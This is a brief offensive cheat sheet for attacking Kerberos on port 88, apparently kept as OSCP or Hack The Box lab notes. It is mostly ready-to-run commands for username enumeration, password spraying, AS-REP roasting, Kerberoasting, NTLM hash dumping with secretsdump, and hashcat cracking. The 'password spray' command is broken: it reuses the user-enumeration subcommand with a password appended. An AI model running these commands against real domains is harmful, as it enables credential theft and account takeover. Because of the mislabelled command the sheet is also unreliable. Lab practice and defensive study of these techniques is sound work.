# Kerberos

### Port: 88

## Service Usage

Rare on current OSCP (AD-only boxes). Keep this lean.
Validate users via kerbrute
```bash
~/tools/kerbrute_linux_amd64 userenum --dc 10.129.143.126 -d htb.local ~/tools/SecLists/Usernames/Names/names.txt
```
Password spray via kerbrute
```bash
~/tools/kerbrute_linux_amd64 userenum --dc 10.129.143.126 -d htb.local ~/tools/SecLists/Usernames/Names/names.txt 'Spring2026'
```
Get a TGT if you have creds and a clock-synced box
```bash
impacket-getTGT $domain/$un:$pw
```

AS-REP roast (harvest crackable hashes if pre-auth disabled)
```bash
impacket-GetNPUsers "domain.local/" -dc-ip 10.129.143.126 -usersfile users.txt -format hashcat -outputfile hash.output
```

Kerberoast (request SPNs) with creds
```bash
impacket-GetUserSPNs $domain/$un:$pw -dc-ip $ip
```

Dump secrets (NTLM hashes) with creds
```bash
impacket-secretsdump $domain/$un:$pw@$ip
```

## AS-REP and Kerberoast

AS-REP roast → crack
```bash
impacket-GetNPUsers $domain/ -usersfile users.txt -dc-ip $ip -no-pass -format hashcat > asrep.txt
hashcat -m 18200 asrep.txt wordlist.txt
```

Kerberoast → crack
```bash
impacket-GetUserSPNs $domain/$un:$pw -dc-ip $ip -request -outputfile kerberoast.txt
hashcat -m 13100 kerberoast.txt wordlist.txt
```

Clock skew fix (KRB_AP_ERR_SKEW)
```bash
sudo faketime "$(ntpdate -q $ntp_ip | cut -d ' ' -f 1,2)"
```